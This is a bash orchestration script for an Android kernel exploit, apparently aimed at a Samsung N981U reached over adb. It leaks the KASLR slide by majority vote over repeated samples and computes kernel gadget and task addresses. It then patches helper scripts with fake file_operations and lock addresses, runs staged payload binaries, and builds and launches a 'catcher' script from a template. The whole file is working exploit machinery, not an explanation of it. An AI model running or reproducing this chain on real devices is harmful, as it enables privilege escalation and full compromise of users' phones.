#!/bin/bash
DIR=$(cd "$(dirname "$0")" && pwd)
D=192.168.31.142:5555
ADB="timeout 12 adb -s $D"
sleep 10
samples=""
for i in 1 2 3 4 5 6; do
  v=$($ADB shell 'cd /data/local/tmp/gl && ./kaslr64k | head -3' 2>/dev/null | sed -n '2p' | sed -n 's/.*best_slide=\(0x[0-9a-f]*\).*/\1/p')
  samples="$samples $v"
done
SLIDE=$(echo $samples | tr ' ' '\n' | grep -v '^$' | sort | uniq -c | sort -rn | head -1 | awk '{print $2}')
echo "SLIDE=$SLIDE"
BASE=$(printf '0x%x' $((0xffffff8008080000 + SLIDE)))
sed -i "s/IONSTACK_KASLR_BASE=0x[0-9a-f]*/IONSTACK_KASLR_BASE=$BASE/" "$DIR"/run_holder_n981u.sh
$ADB push "$DIR"/run_holder_n981u.sh /data/local/tmp/gl/run_holder_n981u.sh >/dev/null 2>&1
$ADB shell 'chmod 755 /data/local/tmp/gl/run_holder_n981u.sh; /data/local/tmp/gl/run_holder_n981u.sh' 2>&1 | tail -1
line=""
for i in $(seq 1 60); do
  line=$(timeout 8 adb -s $D shell 'grep -a "hold-ready" /data/local/tmp/gl/holder.log 2>/dev/null | tail -1' 2>/dev/null | tr -d '\r')
  [ -n "$line" ] && break
  sleep 5
done
echo "HOLD $(echo "$line" | cut -c1-150)"
PAGE=$(echo "$line" | sed -n 's/.*base=\([0-9a-f]*\).*/0x\1/p')
FF=$(echo "$line" | sed -n 's/.*fake_fops=\([0-9a-f]*\).*/0x\1/p')
L1=$(echo "$line" | sed -n 's/.*fake_lock=\([0-9a-f]*\).*/0x\1/p')
L2=$(echo "$line" | sed -n 's/.*fake_lock2=\([0-9a-f]*\).*/0x\1/p')
TASK=$(printf '0x%x' $((0xffffff800ac2f980 + SLIDE)))
PREP=$(printf '0x%x' $((0xffffff800ad65928 + SLIDE)))
FINAL=$(printf '0x%x' $((0xffffff800ad65618 + SLIDE)))
echo "PAGE=$PAGE FF=$FF L1=$L1 L2=$L2"
$ADB shell "cd /data/local/tmp/gl && nohup setsid ./hyb32 $PREP $FF $TASK $L1 0 2000 > pa.log 2>&1 </dev/null & sleep 3" >/dev/null 2>&1
for i in $(seq 1 20); do $ADB shell 'grep -q "stage complete" /data/local/tmp/gl/pa.log' 2>/dev/null && break; sleep 2; done
echo "PREP: $($ADB shell 'tail -1 /data/local/tmp/gl/pa.log' 2>/dev/null | tr -d '\r' | cut -c1-120)"
$ADB shell "cd /data/local/tmp/gl && nohup setsid ./hyb32 $FINAL $FF $TASK $L2 0 2000 > pb.log 2>&1 </dev/null & sleep 3" >/dev/null 2>&1
for i in $(seq 1 20); do $ADB shell 'grep -q "stage complete" /data/local/tmp/gl/pb.log' 2>/dev/null && break; sleep 2; done
echo "FINAL: $($ADB shell 'tail -1 /data/local/tmp/gl/pb.log' 2>/dev/null | tr -d '\r' | cut -c1-120)"
# build launch script from template
python3 - "$SLIDE" "$BASE" "$FF" "$L1" "$L2" "$PAGE" "$DIR" <<'PY'
import sys,re
slide,base,ff,l1,l2,page,adir=sys.argv[1:8]
s=open(adir+'/launch_catcher8.sh').read()
s=re.sub(r'IONSTACK_KASLR_BASE=0x[0-9a-f]+','IONSTACK_KASLR_BASE='+base,s)
s=re.sub(r'IONSTACK_EXPECT_FAKE_FOPS=0x[0-9a-f]+','IONSTACK_EXPECT_FAKE_FOPS='+ff,s)
s=re.sub(r'IONSTACK_FOPS_FAKE_LOCK=0x[0-9a-f]+','IONSTACK_FOPS_FAKE_LOCK='+l1,s)
s=re.sub(r'IONSTACK_FOPS_FAKE_LOCK2=0x[0-9a-f]+','IONSTACK_FOPS_FAKE_LOCK2='+l2,s)
s=re.sub(r'IONSTACK_PAGE_BASE=0x[0-9a-f]+','IONSTACK_PAGE_BASE='+page,s)
s=s.replace('catcher12.log','catcher15.log')
open(adir+'/launch_catcher15.sh','w').write(s)
print('launch built')
PY
$ADB push "$DIR"/launch_catcher15.sh /data/local/tmp/gl/launch_catcher15.sh >/dev/null 2>&1
$ADB shell 'chmod 755 /data/local/tmp/gl/launch_catcher15.sh; rm -f /data/local/tmp/gl/catcher15.log; nohup setsid /data/local/tmp/gl/launch_catcher15.sh </dev/null >/dev/null 2>&1 & sleep 2; echo launched'
sleep 12
$ADB shell 'tail -12 /data/local/tmp/gl/catcher15.log 2>/dev/null | cut -c1-200' 2>&1 | tail -14
